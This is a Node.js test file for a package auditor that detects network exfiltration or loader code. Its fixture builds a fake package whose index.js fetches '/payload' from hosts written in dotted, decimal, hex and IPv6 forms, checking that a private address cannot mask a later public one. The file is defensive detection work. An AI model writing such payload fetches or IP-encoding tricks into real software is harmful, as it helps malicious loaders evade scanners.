"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const { auditEvidence } = require("../src/auditor");

for (const [family, privateHost, publicHost] of [
  ["dotted", "127.0.0.1", "185.220.101.5"],
  ["decimal", "2130706433", "3118228741"],
  ["hex", "0x7f000001", "0xb9dc6505"],
  ["IPv6", "[::1]", "[2606:4700:4700::1111]"]
]) {
  function scan(hosts) {
    return auditEvidence({ packageName: "destination-order", sourceFiles: {
      "package.json": JSON.stringify({ name: "destination-order" }),
      "index.js": 'const https = require("node:https");\n' + hosts.map(host => `https.get("https://${host}/payload");`).join("\n")
    }}).findings.filter(f => f.category === "network-exfil-or-loader");
  }
  test(`${family}: private URL cannot mask a later public destination`, () => {
    assert.equal(scan([privateHost]).length, 0);
    assert.ok(scan([publicHost]).length > 0);
    assert.ok(scan([privateHost, publicHost]).length > 0);
    assert.ok(scan([publicHost, privateHost]).length > 0);
  });
}
